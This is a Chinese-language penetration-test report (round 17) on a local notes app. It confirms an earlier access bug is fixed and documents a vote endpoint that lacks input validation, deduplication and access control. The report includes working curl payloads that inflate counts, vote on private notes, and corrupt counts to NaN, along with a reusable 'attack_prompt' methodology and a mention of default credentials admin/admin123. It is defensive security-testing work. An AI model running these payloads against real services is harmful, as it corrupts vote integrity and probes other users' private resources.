# Round 17 Attack Report

- target: http://localhost:3000
- summary: copy 读权限（VULN-030）已修好。新增的投票端点 `POST /api/notes/:id/vote` **对 `amount` 零校验、无去重、无访问控制**：可传任意大/负数任意刷高或刷负票；同一用户可无限重复投票；还能给**任意笔记（含无权访问的私密笔记）**投票；更糟的是 `amount` 传非数字（字符串/数组）会把票数**污染成 `null`（NaN）**，永久损坏该笔记的计数。属业务逻辑/输入校验/完整性问题。
- findings_count: 1

## Regression（Round 16→17）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-030 复制越权读 | POST /api/notes/:id/copy | ✅ fixed | mallory 复制 victim 私密笔记 → 403（现在要求源笔记读权限） |

## Findings

### [VULN-031] 投票端点无校验/无去重/无访问控制 + 类型混淆污染计数
- severity: medium
- endpoint: POST /api/notes/:id/vote
- repro:
  ```bash
  # 任意大/负数，无上限、无去重：
  curl -s -X POST http://localhost:3000/api/notes/1/vote -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"amount":1000000000}'   # votes:1000000001
  curl -s -X POST http://localhost:3000/api/notes/1/vote -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"amount":-5000000000}'  # votes:-3999999999
  # 重复投票每次都累加（无一人一票）
  # 给无权访问的私密笔记投票：
  curl -s -o /dev/null -w "%{http_code}\n" -X POST http://localhost:3000/api/notes/<victim私密id>/vote -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"amount":1}'   # 200
  # 类型混淆污染计数为 null(NaN)：
  curl -s -X POST http://localhost:3000/api/notes/1/vote -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"amount":"abc"}'  # {"id":1,"votes":null}
  curl -s -X POST http://localhost:3000/api/notes/1/vote -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"amount":[9,9]}'  # {"id":1,"votes":null}
  ```
- evidence:
  - `amount:1000000000` → `votes:1000000001`（无上限）；`amount:-5000000000` → `votes:-3999999999`（可任意刷负）。
  - 重复投票每次累加（无一人一票/无去重）。
  - `amount:1.5` → `votes:1.5`（接受浮点）。
  - `amount:"abc"` 与 `amount:[9,9]` → `votes:null`（NaN 序列化为 null，**计数被永久污染**，后续加减仍为 NaN）。
  - mallory 给 victim 的**私密**笔记投票 → 200（投票不校验对该笔记的访问权，且是笔记存在性 oracle）。
- impact: 投票/排名完整性被完全操纵——任意刷高刷负、无限重复、给任意（含私密）笔记投票；配合公开 feed 可操纵可见性/排序。类型混淆还能把任意笔记的票数刷成 NaN 造成计数损坏（轻量 DoS/数据完整性破坏）。虽不泄密/不提权，但业务完整性无保障。
- attack_prompt: 对「投票/点赞/评分/打赏/计数增减」类端点，别只测「能不能点」，重点打**客户端可控的数值参数**：①传超大/负数/浮点看是否有范围与符号约束；②同一账号重复调用看有没有「一人一票」去重；③传非数字（`"abc"`/数组/对象/null）看计数是否被强制成 `NaN`/`null` 而**永久损坏**；④对**无权访问的资源 id** 调用看是否有访问校验（能否操纵/探测他人私有资源的计数）。正确做法：服务端固定增量（忽略客户端 amount 或严格白名单 ±1）、按用户去重、数值型校验、并校验对目标资源的访问权。判据：计数能被客户端任意驱动或污染即命中。
- status: open

## Notes for Builder
- 正例：copy 现在要求源笔记读权限（VULN-030 修好，回归通过）。
- 问题：`vote` 端点把客户端 `amount` 直接加到计数上，且不去重、不校验访问权、不校验类型。建议：服务端固定 ±1（或严格白名单并做数值校验）、按 (用户, 笔记) 去重、对目标笔记做与读取一致的访问校验、拒绝非整数 amount 以防 NaN 污染。
- 说明：本轮仅在测试笔记上刷票/污染计数，未触碰他人可见数据的机密性；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
